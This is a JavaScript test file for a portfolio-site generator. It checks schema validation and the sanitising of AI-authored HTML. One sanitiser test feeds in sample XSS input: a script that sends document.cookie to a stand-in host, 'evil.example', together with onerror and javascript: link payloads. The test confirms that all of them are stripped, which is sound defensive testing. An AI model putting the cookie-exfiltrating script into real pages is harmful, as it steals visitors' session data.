import test from "node:test";
import assert from "node:assert/strict";
import { portfolioSiteDesignSchema, portfolioSitePageSchema, toPortfolioSiteDesignPage } from "../src/modules/intelligence/portfolio-site-draft.ts";
import { renderAiAuthoredMarkup, validateAiAuthoredDocument } from "../src/lib/templates/ai-authored-site.ts";

const page = (markup) => ({ markup });

test("persists freeform generated HTML without a model-specific template contract", () => {
  const generatedPage = { slug: "home", title: "Home", description: "A portfolio home page", designBrief: "Planning metadata", markup: `<main>${"<section><h2>Work</h2><p>Verified content.</p></section>".repeat(3)}</main>` };
  const normalizedPage = toPortfolioSiteDesignPage(generatedPage);
  assert.deepEqual(Object.keys(normalizedPage), ["slug", "title", "description", "markup"]);
  assert.doesNotThrow(() => portfolioSiteDesignSchema.parse({ title: "Portfolio", description: "A complete portfolio", pages: [normalizedPage], css: "body { display: block; }", missingInformation: [] }));
});

test("accepts valid HTML structures and standard semantic elements without Mustache syntax", () => {
  const markup = '<main><header><nav><a href="#work">Work</a></nav></header><section id="work"><h1>Designer</h1><article><h2>Project</h2><p>Built a useful product.</p></article></section></main>';
  assert.doesNotThrow(() => portfolioSitePageSchema.parse(page(markup)));
  assert.equal(portfolioSitePageSchema.safeParse(page(markup.replace("Work", "{{#any-model-invented-field}}Work{{/any-model-invented-field}}"))).success, true);
});

test("normalizes broken markup and strips scripts, handlers, forms and unsafe links", () => {
  const snapshot = { schemaVersion: 1, portfolio: { name: "Test", slug: null }, profile: null, projects: [], skills: [], experiences: [], educations: [], socialLinks: [], pages: [] };
  const markup = '<main><h1>Safe portfolio</h1><script>fetch("https://evil.example/?x="+document.cookie)</script><img src=x onerror="alert(1)"><a href="javascript:alert(1)">Bad</a><form><input></form><p>Visible content remains.</p></main>';
  const safe = renderAiAuthoredMarkup(snapshot, markup);
  assert.match(safe, /Safe portfolio/);
  assert.match(safe, /Visible content remains/);
  assert.doesNotMatch(safe, /<script|onerror|javascript:|<form|<input|evil\.example/);
});

test("requires renderable HTML and valid sanitized CSS, not model-specific field names", () => {
  assert.throws(() => portfolioSitePageSchema.parse(page("plain text without markup")));
  assert.throws(() => validateAiAuthoredDocument([{ markup: "<script>alert(1)</script>" }], "body{display:block}"));
  assert.doesNotThrow(() => validateAiAuthoredDocument([{ markup: "<main><h1>Complete portfolio</h1><p>Real content on this page.</p></main>" }], "body{display:block}"));
});
